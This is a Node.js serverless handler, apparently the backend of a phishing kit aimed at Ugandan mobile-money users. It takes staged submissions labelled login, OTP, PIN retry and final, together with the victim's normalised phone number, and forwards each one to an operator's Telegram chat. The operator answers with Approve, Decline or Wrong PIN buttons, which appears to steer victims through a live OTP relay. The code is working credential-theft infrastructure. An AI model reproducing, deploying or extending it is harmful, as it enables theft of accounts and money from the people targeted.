import { randomUUID } from 'node:crypto';
import { kv, GATE_TTL } from './_kv.js';
import {
  tg, esc, ADMIN,
  TITLES, LABELS, INSTRUCTIONS, BUTTONS, makeRef,
} from './_tg.js';

/* Normalize any Uganda phone to local 07XXXXXXXX format.
   Handles:
     0771234567        →  0771234567
     771234567         →  0771234567
     +256771234567     →  0771234567
       256771234567    →  0771234567
     0771 234 567      →  0771234567  (spaces stripped) */
function normalizePhoneTo07(raw){
  let digits = String(raw || '').replace(/\D/g, '');   // keep digits only

  // Strip Uganda country code 256
  if (digits.startsWith('256') && digits.length >= 12){
    digits = digits.slice(3);
  }
  // Strip leading 0 so 07xxxxxxxx becomes 7xxxxxxxx for the next check
  if (digits.startsWith('0') && digits.length === 10){
    digits = digits.slice(1);
  }
  // Add leading 0 to a 9-digit Uganda mobile (7xxxxxxxx → 07xxxxxxxx)
  if (/^7\d{8}$/.test(digits)){
    digits = '0' + digits;
  }
  return digits;
}

export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const { gate, phone, payload } = req.body || {};

  if (!['login', 'otp', 'pin_retry', 'final'].includes(gate)) {
    return res.status(400).json({ error: 'Invalid gate' });
  }
  if (typeof phone !== 'string' || !phone.trim()) {
    return res.status(400).json({ error: 'phone is required' });
  }
  if (typeof payload !== 'string' || !payload.trim()) {
    return res.status(400).json({ error: 'payload is required' });
  }

  const id = randomUUID();
  const ref = makeRef();
  const trimmed = payload.length > 1800 ? payload.slice(0, 1800) + '…' : payload;

  // ← the one added line — everything below now uses the 07… form
  const phoneClean = normalizePhoneTo07(phone);

  const text =
    `${TITLES[gate]}\n` +
    `Ref: <code>${esc(ref)}</code>\n\n` +
    `📱 Phone\n<code>${esc(phoneClean)}</code>\n\n` +
    `${LABELS[gate]}\n<code>${esc(trimmed)}</code>\n\n` +
    `${INSTRUCTIONS[gate]}`;

  // The OTP gate gets a third button: Wrong PIN.
  // Every other gate keeps the standard 2-button layout.
  let inline_keyboard;
  if (gate === 'otp') {
    inline_keyboard = [[
      { text: '✅ Approve OTP', callback_data: `gate:approve:${id}` },
      { text: '⚠️ Wrong PIN',  callback_data: `gate:wrongpin:${id}` },
      { text: '❌ Decline OTP', callback_data: `gate:decline:${id}` },
    ]];
  } else {
    inline_keyboard = [[
      { text: BUTTONS[gate][0], callback_data: `gate:approve:${id}` },
      { text: BUTTONS[gate][1], callback_data: `gate:decline:${id}` },
    ]];
  }
  const reply_markup = { inline_keyboard };

  await kv.set(`gate:${id}`, {
    id, ref, gate,
    phone: phoneClean,          // ← stored as 07XXXXXXXX
    payload: trimmed,
    status: 'pending',
    createdAt: Date.now(),
    decidedAt: null,
    telegramMessageId: null,
  }, { ex: GATE_TTL });

  const sent = await tg('sendMessage', {
    chat_id: ADMIN,
    text,
    parse_mode: 'HTML',
    reply_markup,
  });

  if (!sent?.ok) {
    await kv.del(`gate:${id}`);
    return res.status(502).json({ error: 'Could not reach Telegram' });
  }

  const entry = await kv.get(`gate:${id}`);
  if (entry) {
    entry.telegramMessageId = sent.result.message_id;
    await kv.set(`gate:${id}`, entry, { ex: GATE_TTL });
  }

  console.log(`[gate] ${gate} request ${ref} sent`);
  res.json({ id, ref });
}